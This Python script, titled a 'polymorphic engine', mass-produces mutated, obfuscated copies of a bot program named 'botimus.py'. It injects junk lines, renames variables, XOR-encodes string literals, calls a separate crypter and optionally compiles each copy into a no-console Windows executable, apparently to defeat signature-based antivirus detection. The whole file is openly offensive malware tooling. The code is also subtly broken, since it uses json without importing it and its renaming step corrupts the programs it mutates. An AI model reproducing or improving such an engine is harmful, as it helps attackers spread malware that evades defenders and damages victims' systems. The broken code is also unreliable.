#!/usr/bin/env python3
"""
PROMETHEUS POLYMORPHIC ENGINE - Unlimited Variants
"""
import os, sys, random, string, hashlib, base64, time, shutil, subprocess

CONFIG = {
    "count": 50,
    "output_dir": "variants",
    "source": "botimus.py",
    "crypter": "prometheus_crypter.py",
}

def generate_variant_id():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=8))

def mutate_code(source):
    """Generate a mutated version of the source code."""
    lines = source.split('\n')
    mutated = []
    
    # Track which lines are comments/empty
    for line in lines:
        if line.strip().startswith('#'):
            mutated.append(line)
            continue
        
        # Randomly add junk lines
        if random.random() < 0.05:
            mutated.append(f"    _x{random.randint(1000,9999)} = {random.randint(1,1000)}  # {''.join(random.choices(string.ascii_letters, k=10))}")
        
        # Randomly rename variables in the line
        if '=' in line and not line.strip().startswith('def') and not line.strip().startswith('class'):
            parts = line.split('=')
            if len(parts) == 2 and random.random() < 0.3:
                var = ''.join(random.choices(string.ascii_lowercase, k=random.randint(3,8)))
                parts[0] = var
                mutated.append('='.join(parts))
                continue
        
        # Randomly change string literals (if any)
        if '"' in line and random.random() < 0.1:
            import re
            line = re.sub(r'"([^"]*)"', lambda m: f"''.join(chr(ord(c)^{random.randint(1,10)}) for c in '{''.join(chr(ord(c)^random.randint(1,10)) for c in m.group(1))}')", line)
        
        mutated.append(line)
    
    # Add random junk at the end
    for _ in range(random.randint(1, 3)):
        mutated.append(f"__JUNK_{random.randint(1000,9999)} = {random.randint(1,1000)}")
    
    return '\n'.join(mutated)

def generate_variant(source_file, output_dir, idx):
    """Generate a single variant."""
    variant_id = generate_variant_id()
    variant_file = os.path.join(output_dir, f"botimus_{variant_id}.py")
    
    with open(source_file, 'r') as f:
        source = f.read()
    
    # Mutate the source
    mutated = mutate_code(source)
    
    # Write variant
    with open(variant_file, 'w') as f:
        f.write(mutated)
    
    # Obfuscate the variant
    obf_file = os.path.join(output_dir, f"botimus_{variant_id}_obf.py")
    try:
        subprocess.run([sys.executable, CONFIG["crypter"], variant_file, obf_file], 
                      capture_output=True, timeout=30)
    except:
        shutil.copy2(variant_file, obf_file)
    
    # Clean up un-obfuscated variant
    try:
        os.remove(variant_file)
    except:
        pass
    
    # Calculate hash
    with open(obf_file, 'rb') as f:
        file_hash = hashlib.sha256(f.read()).hexdigest()
    
    return {
        'id': variant_id,
        'file': obf_file,
        'hash': file_hash,
        'size': os.path.getsize(obf_file)
    }

def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument('-n', '--count', type=int, default=CONFIG["count"])
    parser.add_argument('-o', '--output', default=CONFIG["output_dir"])
    parser.add_argument('-s', '--source', default=CONFIG["source"])
    parser.add_argument('--compile', action='store_true', help='Compile to EXE')
    args = parser.parse_args()

    CONFIG["count"] = args.count
    CONFIG["output_dir"] = args.output
    CONFIG["source"] = args.source

    os.makedirs(args.output, exist_ok=True)
    
    print(f"[*] Generating {args.count} polymorphic variants...")
    print(f"[*] Output: {args.output}")
    
    variants = []
    for i in range(args.count):
        print(f"[*] Variant {i+1}/{args.count}...", end=' ')
        try:
            v = generate_variant(args.source, args.output, i)
            variants.append(v)
            print(f"✅ {v['hash'][:8]} ({v['size']} bytes)")
        except Exception as e:
            print(f"❌ {e}")
    
    # Summary
    print("\n" + "=" * 50)
    print(f"✅ Generated {len(variants)} variants")
    print(f"Total size: {sum(v['size'] for v in variants) / 1024 / 1024:.2f} MB")
    print(f"Output: {args.output}")
    print("=" * 50)
    
    # Save manifest
    manifest = os.path.join(args.output, 'manifest.json')
    with open(manifest, 'w') as f:
        json.dump(variants, f, indent=2)
    print(f"[+] Manifest saved: {manifest}")
    
    # Compile if requested
    if args.compile:
        print("[*] Compiling variants to EXE...")
        try:
            for v in variants:
                exe = v['file'].replace('.py', '.exe')
                subprocess.run([
                    'pyinstaller', '--onefile', '--noconsole',
                    '--distpath', args.output,
                    '--name', f"botimus_{v['id']}",
                    v['file']
                ], capture_output=True, timeout=60)
        except:
            print("[-] Compilation failed (PyInstaller not installed?)")

if __name__ == "__main__":
    main()
